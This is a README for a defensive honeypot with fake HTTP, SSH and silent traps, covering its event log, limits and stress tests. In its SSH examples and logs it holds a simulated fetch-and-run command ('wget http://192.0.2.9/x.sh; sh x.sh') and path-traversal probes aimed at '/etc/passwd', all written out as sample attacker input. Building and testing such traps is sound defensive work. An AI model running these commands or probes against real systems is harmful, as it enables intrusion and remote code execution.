# honeytrap

A honeypot: a server that nobody should use. It has no real service and no real data, so everybody
who connects to it is worth a look. honeytrap records who came, and what they sent.

**In progress.** There are three traps: `http`, a false web server, `ssh`, a false SSH server, and `silent`,
an open port that never answers. A database for the events is the next step in the
[roadmap](../../ROADMAP.md). All traps use the same core: the limits and the event log on this page.

```console
$ honeytrap run --log events.jsonl --http 8080 --ssh 2222 --tcp 2323
honeytrap: http trap on 127.0.0.1 port 8080
honeytrap: ssh trap on 127.0.0.1 port 2222
honeytrap: silent trap on 127.0.0.1 port 2323
```

## The HTTP trap

Programs that search for open servers often ask for `/.env`. In this file, web applications keep their
passwords. Here it exists, and the password in it is false:

```console
$ curl -s --interface 127.0.0.2 http://127.0.0.1:8080/.env | head -4
APP_ENV=production
DB_HOST=127.0.0.1
DB_DATABASE=shop
DB_USERNAME=shop
```

The fifth line is `DB_PASSWORD`. The client reads the file again, and the password is the same. Then another
address tries two passwords on the login page, and one more sends an attack. The log has all of it. The
last two values are the password that the client sent, and the false one that it got:

```console
$ jq -ac 'select(.event == "request") | [.source, .kind, .target, .status, .password, .bait]' events.jsonl
["127.0.0.2","env","/.env",200,null,"2426726babbf1219"]
["127.0.0.2","env","/.env",200,null,"2426726babbf1219"]
["127.0.0.3","login","/login",403,"wrong",null]
["127.0.0.3","login","/login",403,"2426726babbf1219",null]
["127.0.0.1","traversal","/cgi-bin/.%2e/.%2e/bin/sh",404,null,null]
```

In the fourth line, 127.0.0.3 sends the password that only 127.0.0.2 has seen. **Every address gets another
one**, so these two belong together. Nobody could see this from the addresses alone. A command that finds it:

```console
$ jq -sac '(map(select(.bait) | {(.bait): .source}) | add) as $given | .[]
    | select(.password | in($given)?) | {given_to: $given[.password], used_by: .source}' events.jsonl
{"given_to":"127.0.0.2","used_by":"127.0.0.3"}
```

**Nothing that a client sends is executed, opened, or sent back.** All answers are written in
`decoys.py`, and a request can only choose one of them. These pages exist: `/`, `/login`, `/admin`,
`/wp-login.php`, `/phpmyadmin`, `/manager/html`, `/robots.txt`, `/.git/HEAD`, `/.git/config` and `/.env`. All
others are a 404. A login always fails.

The `kind` says what a request wants. It is found with simple words in the address (`PROBES` in
`decoys.py`). It is only for the log, and it does not say if the attack would work:

| `kind` | Examples |
|---|---|
| `env` | `/.env`, `/api/.env.production` |
| `git` | `/.git/config`. With this folder, somebody can download the source code |
| `secrets` | `/.aws/credentials`, `/id_rsa`, `/wp-config.php` |
| `backup` | `/shop.sql`, `/site.zip`, `/index.php.old` |
| `traversal` | `/?file=../../etc/passwd`, also with the dots encoded once or twice |
| `exploit` | `/vendor/phpunit/eval-stdin.php`, `/cgi-bin/`, `/shell?cd+/tmp` |
| `wordpress` | `/wp-login.php`, `/xmlrpc.php` |
| `database` | `/phpmyadmin/`, `/adminer.php` |
| `tomcat` | `/manager/html`. It asks for a password with HTTP Basic |
| `router` | `/HNAP1`, `/boaform/admin/formLogin` |
| `server` | `/server-status`, `/actuator/env`, `/solr` |
| `login` | `/login`, `/admin`, `/signin` |
| `crawler` | `/robots.txt`, `/favicon.ico` |
| `proxy` | `CONNECT example.com:443`. The client wants to reach others through us |
| `home` | `/` |
| `other` | HTTP, but none of these |
| `malformed` | Not HTTP: TLS, Remote Desktop, or `GET` without a `/` |

## The SSH trap

It looks like Ubuntu, and one login is right: `root` with the password `123456`. After it comes a shell that is
not real. Everything else is refused. All logins and all commands are recorded:

```console
$ sshpass -p 123456 ssh -p 2222 root@127.0.0.1 'uname -a; nproc; cd /tmp && wget http://192.0.2.9/x.sh; sh x.sh'
Linux web01 6.8.0-45-generic #45-Ubuntu SMP PREEMPT_DYNAMIC Fri Aug 30 12:02:04 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux
2
```

Nothing was downloaded, and nothing was started. This is the log of one test with several addresses. One client
wanted to send mail through this computer, and one had a terminal:

```console
$ jq -ac 'select(.event == "login") | [.source, .username, .password, .accepted]' events.jsonl
["127.0.0.3","shop","c8b6c823...",false]
["127.0.0.4","root","admin",false]
["127.0.0.4","root","123456",true]
["127.0.0.4","root","123456",true]
["127.0.0.5","root","123456",true]
$ jq -ac 'select(.event == "command") | [.source, .kind, .command]' events.jsonl
["127.0.0.4","exec","uname -a; nproc; cd /tmp && wget http://192.0.2.9/x.sh; sh x.sh"]
["127.0.0.5","shell","whoami"]
["127.0.0.5","shell","free -m"]
["127.0.0.5","shell","history -c"]
["127.0.0.5","shell","exit"]
$ jq -ac 'select(.event == "forward") | [.source, .kind, .host, .port]' events.jsonl
["127.0.0.4","connect","mail.example.com",25]
```

The first line is the interesting one. This password (I made it shorter here) was only in the `/.env` of the
HTTP trap, and only 127.0.0.2 has seen it. The same `jq` command as above finds it:

```console
{"given_to":"127.0.0.2","used_by":"127.0.0.3"}
```

**There is no real shell.** `shell.py` has a table with 14 commands and their answers. A command is only a key in this
table. What is not in it, such as `wget`, gets no answer, and this looks like success. So a program goes on and
shows its next step. No text of the client comes back, with one exception: in a terminal, a person must see
what they type. There, control characters are shown as `^[`, and never sent back as they are.

**The encryption is not mine.** [asyncssh](https://asyncssh.readthedocs.io) does the protocol, because nobody should
write this alone. But it is a big program that is made to be useful, and a honeypot wants the opposite.
So some things are switched off:

| Switched off | Why |
|---|---|
| Tunnels (`ssh -L`, `-R`, `-D`) | Or attackers reach others through this computer, and the victim sees our address |
| Forwarding of the agent and of X11 | Both open a socket here. For the agent, asyncssh allows it if you say nothing |
| `sftp` and `scp` | No file of an attacker is saved |
| Compression | 16 KB can be 16 MB after it is unpacked. Then no limit would help |
| Slow keys (group 16 and 18) | While one client gets its key, all others wait. Group 18 needs 7 times longer |
| Its line editor | It loses a line that is not finished when the client leaves |

## The silent trap

Many programs speak first, so even a port that says nothing learns a lot. In another run, I used
`curl`, `ssh`, a client that sends a false log line and codes for the terminal, and `nmap -sV`, which asks
"what are you?" in many languages. `nmap` tried 46 times. Some of the 49 results:

```console
$ jq -ac 'select(.event == "data") | .data[:60]' events.jsonl
"SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.20\r\n"
"root\n{\"event\": \"stopped\"}\n\u001b[2J\u00c2\u009b2J"
"GET /nice%20ports%2C/Tri%6Eity.txt%2ebak HTTP/1.0\r\n\r\n"
"\u0003\u0000\u0000*%\u00e0\u0000\u0000\u0000\u0000\u0000Cookie: mstshash=nmap\r\n\u0001\u0000\b\u0000\u0003\u0000\u0000\u0000"
"OPTIONS sip:nm SIP/2.0\r\nVia: SIP/2.0/TCP nm;branch=foo\r\nFrom"
```

The first line tells the version and the system of the client. The second one is still one line, so
the false `stopped` event did not work. The others are a web server, Windows Remote Desktop and
telephony, all asked on the same port within minutes. No honest program does this.

**Read the log with `jq -a`.** Without `-a`, `jq` prints the byte `9b` as it is, and in some
terminals this begins a command. `jq -r` even prints the escape character.

## Install and run

Needs Python 3.11 or newer. I tested it on Linux. It should run on macOS too, but not on Windows.
`asyncssh` is the only package it needs, and this one brings `cryptography`.

```bash
cd projects/07-honeytrap
python3 -m venv .venv && . .venv/bin/activate
pip install -e ".[dev]"

honeytrap run --log events.jsonl --http 8080 --ssh 2222     # stop it with Ctrl+C
curl http://127.0.0.1:8080/.env                             # in a second terminal
ssh -p 2222 root@127.0.0.1                                  # the password is 123456
```

Only your own computer can reach it. To open it for others, use `--host` with an address of this
computer. **Do this only in a network where you are allowed to**, and only on a computer that has
nothing else on it. A container for this is a later step in the roadmap.

| Option | Default | Meaning |
|---|---|---|
| `--log FILE` | | Add the events to this file |
| `--http PORT` | | A port for the HTTP trap. Repeat it for more ports |
| `--ssh PORT` | | The same for the SSH trap |
| `--tcp PORT` | | The same for the silent trap. At least one port is necessary |
| `--host ADDRESS` | 127.0.0.1 | An IPv4 or IPv6 address, not a name |
| `--max-connections N` | 200 | Clients at the same time |
| `--max-per-address N` | 10 | Of these, from one address |
| `--max-per-minute N` | 60 | New connections from one address |
| `--idle-seconds N` | 30 | End a client that sends nothing |
| `--max-seconds N` | 300 | End every client after this time |
| `--max-bytes N` | 16,384 | Read this much from a client. With SSH, it is a bit different: see "Limits for SSH" |
| `--max-log-mb N` | 1,000 | Stop when the log has this size |

| Exit code | Meaning |
|---|---|
| 0 | Stopped with Ctrl+C or SIGTERM |
| 2 | Usage error |
| 3 | It could not start, or it stopped because an event could not be written |

## The event log

| Event | When | Fields |
|---|---|---|
| `started` | All ports are open | `version`, `listeners`, `limits` |
| `connect` | A client comes in | `source_port`, `trap`, `address`, `port` |
| `request` | The HTTP trap has a request, or the client left in the middle of it | See below |
| `login` | Each try to log in with SSH | `username`, `password` or `key`, `accepted`, `agent` |
| `command` | Each command for the SSH trap | `command`, and the `kind`: `exec` (`ssh host id`), `shell` (one line) or `subsystem` (`sftp`) |
| `forward` | A client wants a tunnel | `host`, `port`, and the `kind`: `connect` (`ssh -L`) or `listen` (`ssh -R`) |
| `data` | At the end of a client who sent something | `data` |
| `error` | A trap has a bug | `type`, `function`, `line` |
| `disconnect` | The client is gone | `reason`, `seconds`, `received` (bytes) |
| `status` | Every 60 seconds, also if nothing happens | The numbers below |
| `stopped` | The end | `reason`, and the numbers below |

All events about a client also have the `id` of the connection and the `source`.

A `request` has the `kind`, the `method`, the `target` (the address with everything after `?`), the
`agent` (the program, as it says itself), the `username` and `password` if there are any, the `bait` if
the false password was sent, and the `status` of the answer. `null` means that there was none. Each of
them is cut after 200 characters. This is only for a quick look: `data` always has every byte.

A `command` that ends with `\u0003` was typed in a terminal, and then cancelled with Ctrl+C.

In a `login`, the `agent` is the program of the client, as it says itself. The `key` is only the fingerprint, and a
key is never accepted. But if the same key comes from two addresses, it is the same person.

**With SSH, the event `data` has only the beginning**: the version of the client, and the lists of algorithms that it
knows. They are different for each program. After this, everything is encrypted, and the keys are never
saved. So nobody could read it later, and it would only fill the log.

| `reason` | Who ended the connection |
|---|---|
| `client` | The client closed it |
| `lost` | The network, or a client that did not say goodbye. Port scanners do this |
| `idle`, `time`, `size` | A limit: no new byte, too long, too much |
| `server` | The trap was finished |
| `stopped`, `error` | The honeypot was stopped, or the trap has a bug |

`status` and `stopped` have the number of `open` clients, and what happened since the start:
`accepted`, `refused_full` (no free place), `refused_address` (too many open connections from one
address), `refused_rate` (too many in this minute), `accept_errors` and `trap_errors`.

If the log ends without `stopped`, the program crashed or somebody killed it.

In `data` and `request`, each character is one byte (latin-1), so nothing is lost. In Python,
`event["data"].encode("latin-1")` gives the bytes back.

## How it works

1. **Accept** (`server.py`). One task for each port waits for clients. `_admit` checks the three
   limits for connections. A client that is over a limit is closed at once, and only counted.
2. **Serve.** Every client has its own `asyncio` task. This is one program that takes turns, and not
   200 threads. A client that is slow holds only itself.
3. **Read** (`connection.py`). The trap gets a `Connection` and never the socket. `read()` checks the
   time and the size, and it raises `Ended` when the connection is over. So a new trap cannot
   forget a limit. The `Connection` also keeps every byte, and the server writes them at the end. So
   a trap cannot forget the evidence either, also if it has a bug.
4. **Understand** (`httptrap.py`). It waits for the end of the request and splits it into its parts.
   It writes the `request` first, and answers then.
5. **Answer** (`decoys.py`). `answer_for` looks for the page, and `classify` for the `kind`. These are
   two questions: what is there, and what did they want?
6. **SSH** (`sshtrap.py`). asyncssh wants a socket, but it must not get the one of the client, or it would read
   without a limit. So it gets one end of a `socketpair()`, a cable inside the program. Two small functions
   copy the bytes between the other end and the `Connection`. `Visitor` says who can log in, and `Session` is
   the false shell. The answers are in `shell.py`.
7. **Record** (`eventlog.py`). One event is one line of JSON, and it is written at once.
8. **Stop.** All tasks are in one `TaskGroup`. If the log fails, the task that notices it raises
   `LogFailed`, and the group cancels all others.

### Limits for SSH

One key that somebody presses is 1 byte, but a packet of 36 bytes. With 16 KB from the network, a person could
press only 390 keys. So there are two limits:

- **The log**: 16,384 characters for all that the client writes, and for all that we answer. Each event costs 50 more.
- **The network**: 4 times `--max-bytes`. This is for the processor, because each packet has to be decrypted.

Both end the connection with `size`. There are 6 tries for a login, as in OpenSSH.

## An attacker against the honeypot

The limits are here because the client is an enemy. I tried these attacks on the running program:

| Attack | Result |
|---|---|
| One byte every half second, for ever (Slowloris) | Never idle, but ended by `--max-seconds`. What it sent is in the log |
| 100,000 bytes at once | The first 16,384 are read and recorded, then closed |
| 300 single bytes | One `data` event, not 300 |
| 2,000,000 connections in a minute from 4 addresses | 480 accepted, all others counted. 24 MB of memory. A quiet client in the middle of a flood was still ended after exactly 30 seconds |
| A new line, a false event and terminal codes in the data | Escaped, still one line |
| 200 clients who send 16,000 bytes and wait | 27 MB of memory. The next client is refused |
| `nmap -sV` | On the silent port, 46 connections, all recorded. On the HTTP port, `nmap` says: `nginx` |
| `hydra`, 8 guesses for the login page and 8 for `/manager/html` | All 16 are in the log, each one once. It found no valid one |
| 480,575 HTTP connections in 20 seconds from 4 addresses | 480 of them answered. 26 MB of memory. Somebody else got the page in less than 1 ms |
| 2,214 requests of the scripts `http-enum` and `http-git` of `nmap` | No error in the trap |
| 1 MB of `"`, `%`, `&` or `\` in one request, with a larger `--max-bytes` | Less than 0.2 seconds, and with the normal 16 KB less than 3 ms |
| `hydra` against SSH, 8 passwords | It found `123456` and stopped. All 6 tries that it made are in the log |
| `nmap -sV` on the SSH port | It says: `OpenSSH 9.6p1 Ubuntu 3ubuntu13.5` |
| `ssh -L`, `-R`, `-A`, `sftp`, `scp` | All refused, and recorded except `-A`. A web server behind the tunnel got no request |
| 310,767 SSH connections in 20 seconds from 4 addresses | 240 of them answered. 51 MB of memory. Somebody else logged in 35 times, and it took 36 ms at most |
| 24,000 damaged SSH connections: changed bytes in the beginning, or false packets after the login | No error in the trap, no file and no connection left open |
| 15,000 keys in one packet | The others wait 8 ms. At first, it was **8.6 seconds** |

The flood showed that my first version was too weak. It limited only how many connections are open at
the same time. 4 clients with short connections wrote **250 MB of log in each second**, because an unusual
byte needs 6 characters in JSON (`\u0000`). The log was full after 4 seconds, and then the honeypot
stops. So there is now a limit for new connections in a minute. One address now needs more than 2.5
hours.

`nmap` showed the second mistake. At first, every address with `/admin` or `/login` in it had the login
page, to catch more passwords. `http-enum` found **323 admin folders**, and also Cisco, Citrix and
McAfee, all on one server. Nobody believes this. Now it finds 7 pages.

The third mistake was in the terminal of the SSH trap. It sent each key back in its own packet, and each packet
has to be encrypted. So one client with one packet could stop the whole honeypot for 8.6 seconds, and
again, and again. Now everything that comes together is answered together. A test that failed only on a busy computer
showed me this.

## Security decisions

| Decision | Reason |
|---|---|
| It listens on 127.0.0.1 if you do not say more | Nobody should open a honeypot to the world by accident |
| No log, no honeypot: it stops if an event cannot be written | It would only be an open port, and nobody would notice |
| The log has a maximum size, and old lines are never deleted | Or a flood could wash away the real attack, or fill the disk of the computer |
| The last 1,024 bytes are only for the `stopped` event | A full log can still say that it is full |
| It notices when somebody deletes the log | Linux keeps an open file without a name. Every write would work and be lost |
| Refused clients are counted, but not written | One line for each of them would help the flood. Their address is in the log already, because the limit is for addresses with other connections |
| An IPv6 network (/64) counts as one address | One customer has 2<sup>64</sup> addresses |
| All answers are fixed, and none has a part of the request in it | Or the honeypot could be used to attack others, for example with a link that runs a script |
| One SSH login is right, and not every one | One account has one password. If all of them work, every program sees that this is a trap |
| A command without an answer is not an error | "command not found" ends a program. We want to see what it does next |
| The host keys of SSH are only in memory | There is no secret on the disk. The price is a new key after each start |
| An error in a function that asyncssh calls is kept, and raised again later | asyncssh catches every error, also "the log is full". Then the honeypot would go on without a log |
| The false password is made with HMAC from the address of the client | It needs no memory, and a client that asks twice sees the same file. The key is random and new at each start |
| Everything unusual is a 404, and not a page that invites | See above. A trap that nobody believes catches nobody |
| The login page says `noindex` | A real person should not find it with a search engine, and try a real password |
| One request for each connection | Then there is no question where the second one begins. Whatever comes later is still in `data` |
| No `json.loads` and no XML parser for what a client sends | Thousands of brackets, or an entity that grows, must not be a problem here |
| It does not send a request for anybody | A real proxy would hide attackers behind this address |
| `data` is one event at the end | One event for each piece would make 200 bytes of log from 1 byte |
| It does not use the streams of `asyncio` | They read up to 256 KB from a client before I can count it |
| The accept loop gives the other tasks a turn, each time | `sock_accept()` does not wait if the next client is already there. In a flood, no timeout would end |
| An error in a trap ends one client, not the program | Whoever finds a bug must not get an off switch |
| `error` has the type and the place, not the message | The message can quote the attacker |
| No free file descriptors is a pause of a second, not the end | The same reason. And the program checks at the start if the system allows enough |
| The log has mode 0600 | Real people try real passwords on the wrong server |
| It warns if it runs as root | Then a bug in it would give the whole computer |

## Limits

- **It does not see a half-open scan** (`nmap -sS`). The system answers it, and no connection ever
  reaches the program. [netsentry](../06-netsentry) finds these scans in a recording.
- **Whoever has enough addresses can still stop it.** 20 addresses can take all 200 places. Then the
  honeypot sees nobody else, but `status` shows it. 100 addresses can fill 1,000 MB in 2 minutes, and
  an IPv6 customer with a /48 has 65,536 networks.
- **An attacker can find out that this is a honeypot.** The login page is the same at five addresses,
  `/.git` has only two files, and there is one answer for each connection. It is good enough for
  programs that try every server, but it does not fool a careful person.
- **This is also true for SSH.** `ls` shows nothing, `echo hello` does not answer, and the arrow keys show `^[[A`.
  The password `123456` is in this public repository. In the list of algorithms, there are some that OpenSSH does
  not have. After a restart, there is a new host key, and a client that comes back gets a warning.
- **Some SSH logins are not recorded.** If a name or a password is not UTF-8, or has a control character, asyncssh ends the
  connection before it asks this program. The log has only `connect`, `data` and `disconnect` then. Some special
  characters are changed to normal ones, for example `①` to `1`.
- **One SSH command with more than 64 KB is lost**, because it can be decrypted only as a whole. The `reason` is `size`.
- Bytes that are not UTF-8 are in a `command` as `\xff`. If somebody really types `\xff`, it looks the same.
- With SSH, one address can fill 1,000 MB of log in about an hour: 60 connections in a minute, and up to 283 KB for each.
- asyncssh is a big program that reads what attackers send. A mistake in it is a mistake here. Update it, and do not
  run this as root.
- **The `kind` is a guess from the address.** An attack in a header, such as Log4Shell in the
  `User-Agent`, is in `data`, but its `kind` is `home` or `other`. A normal page called `/shelley` is an
  `exploit`.
- A body in chunks (`Transfer-Encoding: chunked`) is only in `data`. There, no login is found. The same
  is true for XML and for uploaded files.
- There is no HTTPS. A client that tries it gets a 400, and the first bytes are in the log.
- The log has passwords as they were typed. This is the purpose, and the reason for mode 0600.
- After a restart, the false passwords are other ones. The log still knows the old ones.
- The source is the last computer on the way. It can be a proxy, or a victim itself. It is not a proof
  of who did it.
- IP addresses are personal data in many countries. The legal notes are a later step.
- After a `kill -9` or a power cut, what the open clients have sent is lost. Their `connect` is there.
- The log is written by the same task that serves the clients. If the disk is slow, everybody waits.
- For a new log, stop the program, move the file and start again. If you only rename the file, it
  goes on in the old one.
- If the log had another mode before, it keeps it.
- One `--host` for all ports. For IPv4 and IPv6 together, start it twice, with two logs.

## Tests

```bash
pytest
```

The tests start the honeypot on 127.0.0.1 and attack it with normal sockets. They never leave the
computer. On Linux, all of 127.0.0.0/8 is the same computer, so one test can be clients from many
addresses. On macOS, these tests need more addresses on `lo0`.

I also broke the code in small ways, to see if a test notices. In the core, 205 of 222 are noticed,
in the HTTP trap 349 of 360, and in the SSH trap 274 of 295. The others are things such as a file that is not closed just before the
program ends, or a key of 33 bytes and not 32. No limit is among them.
